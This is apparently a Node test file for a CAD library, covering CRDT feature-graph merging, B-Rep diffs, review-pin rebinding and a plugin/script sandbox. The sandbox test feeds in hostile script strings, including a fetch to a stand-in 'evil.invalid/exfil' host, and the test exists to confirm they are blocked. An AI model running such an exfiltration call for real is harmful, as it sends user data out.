import test from 'node:test';
import assert from 'node:assert/strict';
import {
  FeatureGraphCrdt,
  computeGeometryDiff,
  resolveReviewPin,
  resolveReviewPinWithLineage,
  resolveReviewPinWithBrepLineage,
  reconcileMergedFeatureGraph,
  reconcileFeatureGraphWithBrep,
  computeBrepFingerprint,
  computeBrepRevisionDiff,
  anchorReviewPinOnBrep,
  rebindReviewPinOnBrep,
  renderBrepRevisionDiffSvg,
  evaluateCadPart,
  booleanAnalytic,
  synthesizeParametricGraph,
  checkCopilotGraphDfm,
  autoRepairGraphDfm,
  computeParameterImpact,
  renderCopilotFeatureDagSvg,
  CadNodeGraphEngine,
  compileNodeGraphToTypeScript,
  parseTypeScriptToNodeGraph,
  runSandboxedCadScript,
  generateCustomFeatureUiBindings,
  packagePluginForMarketplace,
  buildAcousticDiffuserNodeGraph,
  renderNodeGraphSvg,
} from '../dist/index.js';

test('#1563 FeatureGraphCrdt converges deterministically across peers, computes 3D geometry diff & re-anchors review pins', () => {
  const peerA = new FeatureGraphCrdt('peer-A');
  const peerB = new FeatureGraphCrdt('peer-B');

  const op1 = peerA.upsertFeature('f1', 'extrude', { height: 10 }, 1, 1000);
  const op2 = peerB.upsertFeature('f2', 'fillet', { radius: 2 }, 2, 1005);
  const op3 = peerB.upsertFeature('f1', 'extrude', { height: 15 }, 1, 1010);

  peerA.mergeState([op2, op3]);
  peerB.mergeState([op1]);

  assert.deepEqual(peerA.getActiveFeatures(), peerB.getActiveFeatures());
  assert.equal(peerA.getActiveFeatures().find(f => f.id === 'f1')?.params.height, 15);

  const diff = computeGeometryDiff(
    [{ id: 'body_0', volumeMM3: 1000, centroid: [0, 0, 5], faceIds: ['f0', 'f1'] }],
    [
      { id: 'body_0', volumeMM3: 1200, centroid: [0, 0, 6], faceIds: ['f0', 'f1'] },
      { id: 'boss_1', volumeMM3: 150, centroid: [10, 0, 12], faceIds: ['f2'] },
    ],
  );
  assert.deepEqual(diff.added, ['boss_1']);
  assert.deepEqual(diff.modified, ['body_0']);
  assert.equal(diff.totalVolumeDeltaMM3, 350);

  const pin = {
    id: 'pin-1',
    faceTnpId: 'extrude.top',
    localUv: [0.5, 0.5],
    worldPositionMM: [0, 0, 10],
    author: 'alice',
    resolved: false,
    comments: [{ id: 'c1', author: 'alice', text: 'Add 2mm fillet', timestampMs: 1000 }],
  };
  const anchored = resolveReviewPin(pin, (id) => (id === 'extrude.top' ? [0, 0, 15] : null));
  assert.equal(anchored.attached, true);
  assert.deepEqual(anchored.pin.worldPositionMM, [0, 0, 15]);
});

test('#1563 per-parameter CRDT Strong Eventual Consistency (identical B-Rep hash) + TNP v3 B-Rep diff & pin rebinding', () => {
  // 1. Concurrent per-parameter edits on SAME feature by 3 peers delivered in scrambled orders
  const alice = new FeatureGraphCrdt('peer-alice');
  const bob = new FeatureGraphCrdt('peer-bob');
  const carol = new FeatureGraphCrdt('peer-carol');

  const initOp = alice.upsertFeature('housing', 'extrude', { width: 80, depth: 50, height: 18 }, 1, 1000);
  bob.mergeState([initOp]);
  carol.mergeState([initOp]);

  // Concurrent edits: Alice widens X=80->96, Bob raises Z=18->24, Carol adds boss feature
  const opAliceW = alice.updateFeatureParam('housing', 'width', 96, 1010);
  const opBobH = bob.updateFeatureParam('housing', 'height', 24, 1012);
  const opCarolBoss = carol.upsertFeature('boss', 'cylinder', { cx: 48, cy: 25, radius: 12, height: 10 }, 2, 1015);

  // Deliver in completely different orders
  alice.mergeState([opCarolBoss, opBobH]);
  bob.mergeState([opAliceW, opCarolBoss]);
  carol.mergeState([opBobH, opAliceW, opAliceW]); // duplicate op idempotency check!

  assert.equal(alice.stateDigest(), bob.stateDigest());
  assert.equal(bob.stateDigest(), carol.stateDigest());

  const mergedHousing = alice.getActiveFeatures().find(f => f.id === 'housing');
  assert.equal(mergedHousing.params.width, 96, 'Alice width edit preserved');
  assert.equal(mergedHousing.params.height, 24, 'Bob height edit preserved without clobbering Alice');
  assert.equal(mergedHousing.params.depth, 50);

  // 2. Build real B-Reps from each peer's converged CRDT state -> 100% identical B-Rep hash
  const buildFromCrdt = (crdt) => {
    const h = crdt.getActiveFeatures().find(f => f.id === 'housing').params;
    const base = evaluateCadPart({
      format: 'barocss-cad-part', version: 1, units: 'mm', parameters: {},
      features: [
        { id: 'sk', kind: 'sketch', profile: 'rectangle', min: [0, 0], max: [h.width, h.depth] },
        { id: 'ex', kind: 'extrude', sketch: 'sk', height: h.height, from: 0 },
      ],
    }).outputs[0].brep;
    const boss = crdt.getActiveFeatures().find(f => f.id === 'boss');
    if (!boss) return base;
    const bp = boss.params;
    const bossCyl = evaluateCadPart({
      format: 'barocss-cad-part', version: 1, units: 'mm', parameters: {},
      features: [
        { id: 'bsk', kind: 'sketch', profile: 'circle', center: [bp.cx, bp.cy], radius: bp.radius },
        { id: 'bex', kind: 'extrude', sketch: 'bsk', height: bp.height, from: h.height },
      ],
    }).outputs[0].brep;
    return booleanAnalytic(base, bossCyl, 'union', { id: 'merged_part' });
  };

  const rev0 = evaluateCadPart({
    format: 'barocss-cad-part', version: 1, units: 'mm', parameters: {},
    features: [
      { id: 'sk', kind: 'sketch', profile: 'rectangle', min: [0, 0], max: [80, 50] },
      { id: 'ex', kind: 'extrude', sketch: 'sk', height: 18, from: 0 },
    ],
  }).outputs[0].brep;
  const revAlice = buildFromCrdt(alice);
  const revBob = buildFromCrdt(bob);
  const revCarol = buildFromCrdt(carol);

  assert.equal(computeBrepFingerprint(revAlice), computeBrepFingerprint(revBob));
  assert.equal(computeBrepFingerprint(revBob), computeBrepFingerprint(revCarol));

  // 3. Real B-Rep Revision Diff + TNP v3 Review Pin Rebinding
  const pinTop = anchorReviewPinOnBrep(rev0, {
    id: 'PIN-1', faceSelector: 'ex.top', author: 'alice', comment: 'Check boss clearance',
  });
  const pinSide = anchorReviewPinOnBrep(rev0, {
    id: 'PIN-2', faceSelector: 'ex.side1', author: 'bob', comment: 'Machining datum B',
  });
  const diff = computeBrepRevisionDiff(rev0, revAlice);
  assert.ok(diff.addedFaceIds.length >= 2, 'added boss faces detected');
  assert.ok(diff.modifiedFaceIds.length >= 1, 'modified housing faces detected');
  assert.ok(diff.volumeDeltaMM3 > 40_000);
  assert.ok(diff.addedVolumeMM3 > 40_000);

  const rebound1 = rebindReviewPinOnBrep(rev0, revAlice, pinTop);
  const rebound2 = rebindReviewPinOnBrep(rev0, revAlice, pinSide);
  assert.equal(rebound1.attached, true);
  assert.equal(rebound2.attached, true);
  assert.ok(Math.abs(rebound1.pin.worldPositionMM[2] - 24) < 0.1, `top pin moved Z=18->24 (got ${rebound1.pin.worldPositionMM[2]})`);

  const svg = renderBrepRevisionDiffSvg(rev0, revAlice, diff, [rebound1, rebound2]);
  assert.ok(svg.startsWith('<svg') && svg.includes('3D B-REP DIFF') && svg.includes('PIN-1'));
});

test('#1567 synthesizeParametricGraph & autoRepairGraphDfm generate and auto-fix DFM-compliant parametric graphs', () => {
  const graph = synthesizeParametricGraph('80x50x25 mm ABS injection enclosure with 0.6 mm wall and 4 M1 holes');
  assert.equal(graph.process, 'injection');
  assert.equal(graph.material, 'abs');
  assert.ok(graph.parameters.some(p => p.name === 'W' && p.valueMM === 80));
  assert.ok(graph.features.some(f => f.kind === 'draft'));

  const violations = checkCopilotGraphDfm(graph);
  assert.ok(violations.length >= 2, 'expected min-wall and min-hole-diameter violations');

  const repair = autoRepairGraphDfm(graph);
  assert.equal(repair.fullyResolved, true);
  assert.equal(repair.violationsAfter.length, 0);
  assert.ok(repair.appliedFixes.length >= 2);

  // Korean flange + 608 bearing seat standard library mapping + parameter impact + Feature-DAG SVG
  const flange = synthesizeParametricGraph('M6 볼트 4개 플랜지, 608 베어링 시트 Ø22 mm CNC 알루미늄');
  assert.equal(flange.family, 'flange');
  assert.equal(flange.standardLibraryRef, 'bearing.ts (ISO 608)');
  const impact = computeParameterImpact(flange, 'W');
  assert.ok(impact.includes('sketch_base') && impact.includes('extrude_main'));
  const dagSvg = renderCopilotFeatureDagSvg(flange, { highlightedParam: 'W' });
  assert.ok(dagSvg.startsWith('<svg') && dagSvg.includes('FEATURE DAG'));
});

test('#1579 CadNodeGraphEngine evaluates DAG visual scripts and enforces plugin sandbox capabilities', () => {
  const engine = new CadNodeGraphEngine(['read-geometry', 'emit-features', 'read-parameters']);
  engine.registerPlugin({
    id: 'rib-generator',
    version: '1.0.0',
    capabilities: ['emit-features'],
    nodes: [{
      type: 'custom.rib',
      requiredCapabilities: ['emit-features'],
      evaluate: (inputs) => ({ kind: 'rib', lengthMM: Number(inputs.len ?? 10) }),
    }],
  });

  const res = engine.evaluate({
    nodes: [
      { id: 'w', type: 'const.number', config: { value: 20 } },
      { id: 's', type: 'const.number', config: { value: 2 } },
      { id: 'len', type: 'math.mul' },
      { id: 'rib', type: 'custom.rib' },
    ],
    edges: [
      { fromNode: 'w', toNode: 'len', toPort: 'a' },
      { fromNode: 's', toNode: 'len', toPort: 'b' },
      { fromNode: 'len', toNode: 'rib', toPort: 'len' },
    ],
  });
  assert.deepEqual(res.outputs.get('rib'), { kind: 'rib', lengthMM: 40 });

  assert.throws(() => engine.registerPlugin({
    id: 'bad-exporter',
    version: '1.0.0',
    capabilities: ['export-mesh'],
    nodes: [],
  }), /ungranted capability/);
});

test('#1579 61-node acoustic diffuser incremental dirty-propagation (<50ms), Graph<->TS sync, 5/5 sandbox blocks & UI/marketplace SDK', () => {
  const engine = new CadNodeGraphEngine(['read-geometry', 'emit-features', 'read-parameters']);
  const graph = buildAcousticDiffuserNodeGraph({ panelWidthMM: 280, waveAmplitudeMM: 44, qrdPrime: 7 });
  assert.ok(graph.nodes.length >= 50, `expected >= 50 nodes, got ${graph.nodes.length}`);

  // Cold full evaluation
  const cold = engine.evaluateIncremental(graph);
  assert.equal(cold.recomputedCount, graph.nodes.length);
  const asm = cold.outputs.get('g_assembly');
  assert.equal(asm.cells.length, 49);

  // Incremental drag on frame width: ALL 49 field cell nodes remain 100% cached!
  const frameDragged = buildAcousticDiffuserNodeGraph({ panelWidthMM: 320, waveAmplitudeMM: 44, qrdPrime: 7 });
  const incFrame = engine.evaluateIncremental(frameDragged);
  assert.ok(incFrame.elapsedMs < 50, `incremental frame drag ${incFrame.elapsedMs}ms >= 50ms`);
  assert.ok(incFrame.cachedCount >= 55, `expected >= 55 cached nodes, got ${incFrame.cachedCount}`);
  assert.ok(incFrame.recomputedCount <= 5, `expected <= 5 dirty nodes, got ${incFrame.recomputedCount}`);

  // Incremental drag on wave amplitude: frame branch stays cached & < 50 ms!
  const ampDragged = buildAcousticDiffuserNodeGraph({ panelWidthMM: 320, waveAmplitudeMM: 62, qrdPrime: 7 });
  const incAmp = engine.evaluateIncremental(ampDragged);
  assert.ok(incAmp.elapsedMs < 50, `incremental amp drag ${incAmp.elapsedMs}ms >= 50ms`);
  assert.ok(incAmp.cachedNodeIds.includes('g_frame'), 'frame branch should stay cached on wave slider drag');

  // Bidirectional Node Graph <-> TypeScript round-trip sync
  const tsSource = compileNodeGraphToTypeScript(ampDragged);
  assert.ok(tsSource.includes('export function buildParametricModel'));
  const roundTripped = parseTypeScriptToNodeGraph(tsSource);
  assert.equal(roundTripped.nodes.length, ampDragged.nodes.length);
  assert.equal(roundTripped.edges.length, ampDragged.edges.length);
  const rtEngine = new CadNodeGraphEngine(['read-geometry', 'emit-features', 'read-parameters']);
  const rtEval = rtEngine.evaluate(roundTripped);
  assert.deepEqual(rtEval.outputs.get('g_assembly'), incAmp.outputs.get('g_assembly'));

  // Sandboxed script execution: valid script passes + 5/5 hostile scripts blocked
  const safeRes = runSandboxedCadScript(
    'let total = 0; for (let i = 0; i < 4; i++) { ctx.allocBytes(256); ctx.emitSolid({ kind: "box", faces: 6 }); total += ctx.params.step; } return total;',
    { step: 12 },
  );
  assert.equal(safeRes.ok, true);
  assert.equal(safeRes.value, 48);
  assert.equal(safeRes.solidsEmitted, 4);

  const infLoop = runSandboxedCadScript('while (true) { }', {}, { maxLoopIterations: 500 });
  assert.equal(infLoop.ok, false);
  assert.equal(infLoop.violation.code, 'INFINITE_LOOP');

  const domAttack = runSandboxedCadScript('return window.location.href;');
  assert.equal(domAttack.ok, false);
  assert.equal(domAttack.violation.code, 'FORBIDDEN_API');

  const netAttack = runSandboxedCadScript('return fetch("https://evil.invalid/exfil");');
  assert.equal(netAttack.ok, false);
  assert.equal(netAttack.violation.code, 'FORBIDDEN_API');

  const memAttack = runSandboxedCadScript('ctx.allocBytes(16 * 1024 * 1024); return 1;', {}, { maxMemoryBytes: 1024 * 1024 });
  assert.equal(memAttack.ok, false);
  assert.equal(memAttack.violation.code, 'MEMORY_BUDGET');

  const geomAttack = runSandboxedCadScript('for (let i = 0; i < 10; i++) { ctx.emitSolid({ kind: "box", faces: 6 }); }', {}, { maxSolids: 4 });
  assert.equal(geomAttack.ok, false);
  assert.equal(geomAttack.violation.code, 'GEOMETRY_BUDGET');

  // Custom feature UI auto-binding + version-pinned Marketplace package
  const manifest = {
    id: 'acoustic.qrd-diffuser',
    name: 'QRD Acoustic Diffuser',
    version: '1.2.0',
    capabilities: ['read-parameters', 'emit-features'],
    parameters: [
      { id: 'panelWidthMM', label: 'Panel Width', kind: 'length', min: 160, max: 600, step: 10, defaultValue: 280, gizmo: 'linear-x' },
      { id: 'waveAmplitudeMM', label: 'Wave Amplitude', kind: 'length', min: 10, max: 90, step: 2, defaultValue: 44, gizmo: 'linear-z' },
      { id: 'twistAngleDeg', label: 'Twist Angle', kind: 'angle', min: -45, max: 45, step: 1, defaultValue: 0, gizmo: 'radial' },
      { id: 'mirrorSymmetry', label: 'Mirror Symmetry', kind: 'toggle', defaultValue: true, gizmo: 'none' },
      { id: 'mountFace', label: 'Mount Face', kind: 'face-selector', defaultValue: 'base.top', gizmo: 'none' },
    ],
    nodes: [{ type: 'acoustic.qrdWell', requiredCapabilities: ['emit-features'], evaluate: () => ({ ok: true }) }],
  };
  const ui = generateCustomFeatureUiBindings(manifest);
  assert.equal(ui.controls.length, 5);
  assert.equal(ui.gizmos.length, 3);
  const pkg = packagePluginForMarketplace(manifest);
  assert.ok(pkg.pinnedRef.startsWith('acoustic.qrd-diffuser@1.2.0#'));
  assert.equal(pkg.verifiedDeterministic, true);

  const svg = renderNodeGraphSvg(ampDragged, incAmp);
  assert.ok(svg.startsWith('<svg') && svg.includes('NODE GRAPH'));
});

test('#5002 reconcileMergedFeatureGraph rebinds unique splits, flags ambiguous splits & deleted refs, and resolves review pins with lineage', () => {
  const peerA = new FeatureGraphCrdt('peer-A');
  const peerB = new FeatureGraphCrdt('peer-B');

  const initBase = peerA.upsertFeature('extrude1', 'extrude', { width: 40, depth: 30, height: 12 }, 1, 1000);
  const initRib = peerA.upsertFeature('rib1', 'extrude', { width: 10, depth: 30, height: 6 }, 2, 1001);
  peerB.mergeState([initBase, initRib]);

  // Peer A deletes rib1 while Peer B concurrently adds features referencing rib1 and split faces on extrude1
  const opDeleteRib = peerA.deleteFeature('rib1', 1010);
  const opBoss = peerB.upsertFeature('boss1', 'cylinder', {
    parentId: 'extrude1',
    targetFace: 'extrude1.side0',
    radius: 4,
    height: 5,
  }, 3, 1011);
  const opPocket = peerB.upsertFeature('pocket1', 'pocket', {
    parentId: 'extrude1',
    targetFace: 'extrude1.top',
    diameter: 8,
    depth: 4,
  }, 4, 1012);
  const opFillet = peerB.upsertFeature('fillet1', 'fillet', {
    parentId: 'rib1',
    targetFace: 'rib1.top',
    radius: 1.5,
  }, 5, 1013);
  const opChamfer = peerB.upsertFeature('chamfer1', 'chamfer', {
    parentId: 'ghost_feature',
    distance: 1,
  }, 6, 1014);

  peerA.mergeState([opBoss, opPocket, opFillet, opChamfer]);
  peerB.mergeState([opDeleteRib]);

  // CRDT convergence remains 100% intact
  assert.equal(peerA.stateDigest(), peerB.stateDigest());

  const tnpResolver = (ref) => {
    if (ref === 'extrude1.side0') {
      return {
        status: 'disambiguated',
        resolvedId: 'extrude1.side0#0',
        candidateIds: ['extrude1.side0#0'],
        confidence: 0.94,
      };
    }
    if (ref === 'extrude1.top') {
      return {
        status: 'ambiguous',
        resolvedId: null,
        candidateIds: ['extrude1.top#1', 'extrude1.top#0'],
        confidence: 0.62,
      };
    }
    if (ref === 'rib1.top') {
      return { status: 'deleted', resolvedId: null, candidateIds: [], confidence: 0 };
    }
    return { status: 'unique', resolvedId: ref, candidateIds: [ref], confidence: 1 };
  };

  const reportA = peerA.reconcile({ resolveTnpRef: tnpResolver });
  const reportB = peerB.reconcile({ resolveTnpRef: tnpResolver });

  assert.deepEqual(reportA, reportB, 'reconciliation output must be identical across peers');
  assert.equal(reportA.valid, false);

  // Unique/disambiguated split is rebound cleanly on boss1
  const reboundBoss = reportA.reboundFeatures.find(f => f.id === 'boss1');
  assert.equal(reboundBoss?.params.targetFace, 'extrude1.side0#0');
  const bossCandidate = reportA.splitRebindCandidates.find(c => c.featureId === 'boss1');
  assert.equal(bossCandidate?.status, 'disambiguated');
  assert.equal(bossCandidate?.reboundId, 'extrude1.side0#0');

  // Ambiguous split is NOT auto-rebound and reports sorted candidateIds
  const reboundPocket = reportA.reboundFeatures.find(f => f.id === 'pocket1');
  assert.equal(reboundPocket?.params.targetFace, 'extrude1.top');
  const pocketCandidate = reportA.splitRebindCandidates.find(c => c.featureId === 'pocket1');
  assert.equal(pocketCandidate?.status, 'ambiguous');
  assert.equal(pocketCandidate?.reboundId, null);
  assert.deepEqual(pocketCandidate?.candidateIds, ['extrude1.top#0', 'extrude1.top#1']);
  assert.ok(
    reportA.unresolvedRefs.some(
      r => r.featureId === 'pocket1' && r.status === 'ambiguous' && r.candidateIds.join(',') === 'extrude1.top#0,extrude1.top#1',
    ),
  );

  // Deleted upstream feature & deleted face + missing upstream feature are flagged
  assert.ok(reportA.unresolvedRefs.some(r => r.featureId === 'fillet1' && r.paramKey === 'parentId' && r.status === 'deleted'));
  assert.ok(reportA.unresolvedRefs.some(r => r.featureId === 'fillet1' && r.paramKey === 'targetFace' && r.status === 'deleted'));
  assert.ok(reportA.unresolvedRefs.some(r => r.featureId === 'chamfer1' && r.paramKey === 'parentId' && r.status === 'missing'));

  // Review pin lineage resolution across all 4 states
  const basePin = {
    id: 'pin-5002',
    faceTnpId: 'extrude1.top',
    localUv: [0.5, 0.5],
    worldPositionMM: [20, 15, 12],
    author: 'alice',
    resolved: false,
    comments: [{ id: 'c1', author: 'alice', text: 'Verify flatness', timestampMs: 1000 }],
  };

  const pinUnique = resolveReviewPinWithLineage(basePin, () => ({
    status: 'unique',
    resolvedFaceTnpId: 'extrude1.top',
    worldPositionMM: [20, 15, 16],
    confidence: 1,
  }));
  assert.equal(pinUnique.attached, true);
  assert.equal(pinUnique.status, 'unique');
  assert.deepEqual(pinUnique.pin.worldPositionMM, [20, 15, 16]);

  const pinDisambig = resolveReviewPinWithLineage(basePin, () => ({
    status: 'disambiguated',
    resolvedFaceTnpId: 'extrude1.top#0',
    worldPositionMM: [10, 15, 12],
    candidateIds: ['extrude1.top#1', 'extrude1.top#0'],
    confidence: 0.91,
  }));
  assert.equal(pinDisambig.attached, true);
  assert.equal(pinDisambig.status, 'disambiguated');
  assert.equal(pinDisambig.pin.faceTnpId, 'extrude1.top#0');
  assert.deepEqual(pinDisambig.candidateIds, ['extrude1.top#0', 'extrude1.top#1']);

  const pinAmbig = resolveReviewPinWithLineage(basePin, () => ({
    status: 'ambiguous',
    candidateIds: ['extrude1.top#1', 'extrude1.top#0'],
    confidence: 0.52,
  }));
  assert.equal(pinAmbig.attached, false);
  assert.equal(pinAmbig.status, 'ambiguous');
  assert.deepEqual(pinAmbig.candidateIds, ['extrude1.top#0', 'extrude1.top#1']);

  const pinDeleted = resolveReviewPinWithLineage(basePin, () => ({
    status: 'deleted',
  }));
  assert.equal(pinDeleted.attached, false);
  assert.equal(pinDeleted.status, 'deleted');
  assert.deepEqual(pinDeleted.candidateIds, []);

  // Real B-Rep lineage mode via resolveReviewPinWithBrepLineage({ beforeBrep, afterBrep })
  const beforeBrep = evaluateCadPart({
    format: 'barocss-cad-part', version: 1, units: 'mm', parameters: {},
    features: [
      { id: 'sk', kind: 'sketch', profile: 'rectangle', min: [0, 0], max: [40, 30] },
      { id: 'ex', kind: 'extrude', sketch: 'sk', height: 12, from: 0 },
    ],
  }).outputs[0].brep;
  const afterBrep = evaluateCadPart({
    format: 'barocss-cad-part', version: 1, units: 'mm', parameters: {},
    features: [
      { id: 'sk', kind: 'sketch', profile: 'rectangle', min: [0, 0], max: [40, 30] },
      { id: 'ex', kind: 'extrude', sketch: 'sk', height: 20, from: 0 },
    ],
  }).outputs[0].brep;
  const brepPin = resolveReviewPinWithBrepLineage(
    { ...basePin, faceTnpId: 'ex.top', worldPositionMM: [20, 15, 12] },
    { beforeBrep, afterBrep },
  );
  assert.equal(brepPin.attached, true);
  assert.ok(brepPin.status === 'unique' || brepPin.status === 'disambiguated');
  assert.ok(Math.abs(brepPin.pin.worldPositionMM[2] - 20) < 1e-3);
});

test('#5002 reconcileMergedFeatureGraph catches cross-feature dimensional conflicts, non-finite params & invalid rebuilt B-Rep', () => {
  const peerA = new FeatureGraphCrdt('peer-A');
  const peerB = new FeatureGraphCrdt('peer-B');

  const initBase = peerA.upsertFeature('extrude1', 'extrude', { width: 20, depth: 20, height: 10 }, 1, 2000);
  peerB.mergeState([initBase]);

  // Concurrent conflict: Peer A shrinks extrude1.width to 8, Peer B adds hole1 with diameter 12
  const opShrink = peerA.updateFeatureParam('extrude1', 'width', 8, 2010);
  const opHole = peerB.upsertFeature('hole1', 'hole', {
    parentId: 'extrude1',
    diameter: 12,
    depth: 10,
  }, 2, 2012);
  const opBadParams = peerB.upsertFeature('bad1', 'extrude', {
    parentId: 'bad1',
    width: Number.NaN,
    height: -5,
  }, 3, 2015);

  peerA.mergeState([opHole, opBadParams]);
  peerB.mergeState([opShrink]);
  assert.equal(peerA.stateDigest(), peerB.stateDigest());

  // Build an intentionally corrupted B-Rep so checkBrep(brep, { strict: true }) fails
  const validBrep = evaluateCadPart({
    format: 'barocss-cad-part', version: 1, units: 'mm', parameters: {},
    features: [
      { id: 'sk', kind: 'sketch', profile: 'rectangle', min: [0, 0], max: [8, 20] },
      { id: 'ex', kind: 'extrude', sketch: 'sk', height: 10, from: 0 },
    ],
  }).outputs[0].brep;
  const corruptedBrep = {
    ...validBrep,
    vertices: validBrep.vertices.map((v, idx) => (idx === 0 ? { ...v, point: [v.point[0] + 5, v.point[1], v.point[2]] } : v)),
  };

  const report = reconcileFeatureGraphWithBrep(peerA, {
    rebuildBrep: () => corruptedBrep,
  });

  assert.equal(report.valid, false);
  assert.equal(report.brepCheck?.valid, false);

  const dimConflict = report.invariantViolations.find(
    v => v.featureId === 'hole1' && v.reason === 'cross-feature-dimension-conflict',
  );
  assert.ok(dimConflict, 'expected cross-feature-dimension-conflict for hole1.diameter >= extrude1.width');
  assert.equal(dimConflict.relatedFeatureId, 'extrude1');
  assert.ok(dimConflict.affectedParams.includes('diameter'));
  assert.ok(dimConflict.affectedParams.includes('extrude1.width'));

  assert.ok(report.invariantViolations.some(v => v.featureId === 'bad1' && v.reason === 'non-finite-parameter'));
  assert.ok(report.invariantViolations.some(v => v.featureId === 'bad1' && v.reason === 'non-positive-extent'));
  assert.ok(report.invariantViolations.some(v => v.featureId === 'bad1' && v.reason === 'self-reference'));

  const brepViolation = report.invariantViolations.find(v => v.reason === 'invalid-rebuilt-brep');
  assert.ok(brepViolation, 'expected invalid-rebuilt-brep violation');
  assert.ok(Array.isArray(brepViolation.brepErrors) && brepViolation.brepErrors.length > 0);

  // Clean valid graph + valid B-Rep passes strictly
  const clean = new FeatureGraphCrdt('peer-clean');
  clean.upsertFeature('extrude1', 'extrude', { width: 20, depth: 20, height: 10 }, 1, 3000);
  clean.upsertFeature('hole1', 'hole', { parentId: 'extrude1', diameter: 6, depth: 10 }, 2, 3001);
  const cleanReport = reconcileFeatureGraphWithBrep(clean, { rebuildBrep: () => validBrep });
  assert.equal(cleanReport.valid, true);
  assert.equal(cleanReport.brepCheck?.valid, true);
  assert.equal(cleanReport.unresolvedRefs.length, 0);
  assert.equal(cleanReport.invariantViolations.length, 0);
});

test('#5002 reconcileMergedFeatureGraph is 100% commutative and order-independent across all merge permutations', () => {
  const peerA = new FeatureGraphCrdt('peer-A');
  const peerB = new FeatureGraphCrdt('peer-B');
  const peerC = new FeatureGraphCrdt('peer-C');

  const opInit = peerA.upsertFeature('base', 'extrude', { width: 10, depth: 20, height: 15 }, 1, 4000);
  peerB.mergeState([opInit]);
  peerC.mergeState([opInit]);

  const opA = peerA.updateFeatureParam('base', 'width', 6, 4010);
  const opB = peerB.upsertFeature('hole', 'hole', { parentId: 'base', targetFace: 'base.top', diameter: 8, depth: 10 }, 2, 4011);
  const opC = peerC.upsertFeature('fillet', 'fillet', { parentId: 'base', targetEdge: 'base.e0', radius: 4 }, 3, 4012);

  const perms = [
    [opA, opB, opC],
    [opA, opC, opB],
    [opB, opA, opC],
    [opB, opC, opA],
    [opC, opA, opB],
    [opC, opB, opA],
  ];

  const resolveTnpRef = (ref) => {
    if (ref === 'base.top') return { status: 'ambiguous', candidateIds: ['base.top#1', 'base.top#0'], confidence: 0.5 };
    if (ref === 'base.e0') return { status: 'rebound', resolvedId: 'base.e0#0', candidateIds: ['base.e0#0'], confidence: 0.99 };
    return { status: 'unique', resolvedId: ref, candidateIds: [ref], confidence: 1 };
  };

  let baselineDigest = null;
  let baselineJson = null;
  for (const perm of perms) {
    const crdt = new FeatureGraphCrdt('observer');
    crdt.mergeState([opInit, ...perm]);
    const digest = crdt.stateDigest();
    const report = reconcileMergedFeatureGraph(crdt.getAllFeatures(), { resolveTnpRef });
    const json = JSON.stringify(report);
    if (baselineDigest === null) {
      baselineDigest = digest;
      baselineJson = json;
    } else {
      assert.equal(digest, baselineDigest);
      assert.equal(json, baselineJson);
    }
  }
});

test('#5170 reconcileMergedFeatureGraph rejects 2-node and 3-node parent cycles, causal order inversions, and null inputs', () => {
  const twoNodeCycle = reconcileMergedFeatureGraph([
    {
      id: 'f1',
      kind: 'extrude',
      orderKey: 1,
      deleted: false,
      clock: { wallMs: 1, logical: 0, peerId: 'A' },
      params: { parentId: 'f2', width: 20, height: 10 },
    },
    {
      id: 'f2',
      kind: 'fillet',
      orderKey: 2,
      deleted: false,
      clock: { wallMs: 2, logical: 0, peerId: 'B' },
      params: { parentId: 'f1', filletRadius: 2 },
    },
  ]);
  assert.equal(twoNodeCycle.valid, false);
  assert.ok(twoNodeCycle.invariantViolations.some(v => v.reason === 'dependency-cycle'));
  assert.ok(twoNodeCycle.invariantViolations.some(v => v.reason === 'causal-order-inversion'));

  const threeNodeCycle = reconcileMergedFeatureGraph([
    { id: 'a', kind: 'extrude', orderKey: 1, deleted: false, clock: { wallMs: 1, logical: 0, peerId: 'A' }, params: { parentId: 'b', height: 10 } },
    { id: 'b', kind: 'fillet', orderKey: 2, deleted: false, clock: { wallMs: 2, logical: 0, peerId: 'B' }, params: { parentId: 'c', radius: 1 } },
    { id: 'c', kind: 'chamfer', orderKey: 3, deleted: false, clock: { wallMs: 3, logical: 0, peerId: 'C' }, params: { parentId: 'a', distance: 1 } },
  ]);
  assert.equal(threeNodeCycle.valid, false);
  assert.ok(threeNodeCycle.invariantViolations.some(v => v.reason === 'dependency-cycle'));

  const forwardRefOnly = reconcileMergedFeatureGraph([
    { id: 'early', kind: 'fillet', orderKey: 1, deleted: false, clock: { wallMs: 1, logical: 0, peerId: 'A' }, params: { parentId: 'late', radius: 1 } },
    { id: 'late', kind: 'extrude', orderKey: 10, deleted: false, clock: { wallMs: 2, logical: 0, peerId: 'B' }, params: { width: 20, height: 10 } },
  ]);
  assert.equal(forwardRefOnly.valid, false);
  assert.ok(forwardRefOnly.invariantViolations.some(v => v.reason === 'causal-order-inversion'));
  assert.ok(!forwardRefOnly.invariantViolations.some(v => v.reason === 'dependency-cycle'));

  assert.throws(() => reconcileMergedFeatureGraph(null), RangeError);
  assert.throws(() => reconcileMergedFeatureGraph([null]), RangeError);
});
